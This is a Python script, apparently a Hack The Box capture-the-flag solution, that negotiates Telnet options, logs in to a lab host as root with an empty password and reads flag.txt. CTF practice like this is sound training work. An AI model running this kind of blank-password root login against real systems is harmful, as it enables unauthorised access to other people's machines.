#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
正确处理Telnet协议的IAC命令
"""
import socket
import time

# Telnet协议常量
IAC = bytes([255])  # Interpret As Command
DONT = bytes([254])
DO = bytes([253])
WONT = bytes([252])
WILL = bytes([251])
SB = bytes([250])   # Subnegotiation Begin
SE = bytes([240])   # Subnegotiation End

def process_telnet_data(data):
    """处理Telnet IAC命令，返回纯文本数据"""
    result = b""
    i = 0
    while i < len(data):
        if data[i:i+1] == IAC:
            # 跳过IAC命令序列
            if i + 1 < len(data):
                cmd = data[i+1:i+2]
                if cmd in [DO, DONT, WILL, WONT]:
                    # 3字节命令: IAC + cmd + option
                    i += 3
                elif cmd == SB:
                    # 子协商，找到SE结束
                    end = data.find(IAC + SE, i)
                    if end != -1:
                        i = end + 2
                    else:
                        i += 2
                else:
                    i += 2
            else:
                i += 1
        else:
            result += data[i:i+1]
            i += 1
    return result

def send_telnet_response(sock, data):
    """对Telnet IAC命令发送响应"""
    i = 0
    while i < len(data):
        if data[i:i+1] == IAC and i + 2 < len(data):
            cmd = data[i+1:i+2]
            opt = data[i+2:i+3]
            
            # 对所有DO/DONT请求回复WONT
            # 对所有WILL/WONT通知回复DONT
            if cmd == DO:
                sock.sendall(IAC + WONT + opt)
            elif cmd == WILL:
                sock.sendall(IAC + DONT + opt)
            
            i += 3
        else:
            i += 1

def attack_htb():
    host = "10.129.98.72"
    port = 23
    
    print(f"[*] 连接 {host}:{port}")
    
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(15)
    
    try:
        s.connect((host, port))
        print("[+] 连接成功")
        
        # 接收并处理初始Telnet协商
        time.sleep(1)
        data = s.recv(4096)
        print(f"[*] 收到 {len(data)} 字节")
        
        # 响应Telnet协商
        send_telnet_response(s, data)
        
        # 提取纯文本
        text = process_telnet_data(data)
        if text:
            print(f"[+] 欢迎信息:\n{text.decode('utf-8', errors='ignore')[:200]}")
        
        # 等待login提示
        time.sleep(1)
        try:
            data = s.recv(4096)
            send_telnet_response(s, data)
            text = process_telnet_data(data)
            print(f"[+] 提示: {text.decode('utf-8', errors='ignore')[:100]}")
        except:
            pass
        
        # 发送用户名
        print("[*] 发送用户名: root")
        s.sendall(b"root\n")
        time.sleep(1)
        
        # 接收密码提示
        data = s.recv(4096)
        send_telnet_response(s, data)
        text = process_telnet_data(data)
        print(f"[+] 提示: {text.decode('utf-8', errors='ignore')[:100]}")
        
        # 发送空密码
        print("[*] 发送空密码")
        s.sendall(b"\n")
        time.sleep(2)
        
        # 接收登录结果
        data = s.recv(4096)
        send_telnet_response(s, data)
        text = process_telnet_data(data)
        print(f"[+] 登录响应:\n{text.decode('utf-8', errors='ignore')[:300]}")
        
        # 发送命令
        print("\n[*] 执行: cat flag.txt")
        s.sendall(b"cat flag.txt\n")
        time.sleep(1)
        
        # 接收flag
        data = s.recv(4096)
        text = process_telnet_data(data)
        
        print("\n" + "="*60)
        print("输出:")
        print("="*60)
        print(text.decode('utf-8', errors='ignore'))
        print("="*60)
        
        s.close()
        print("\n[+] 完成!")
        
    except socket.timeout:
        print("[-] 连接超时")
    except Exception as e:
        print(f"[-] 错误: {e}")
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    attack_htb()
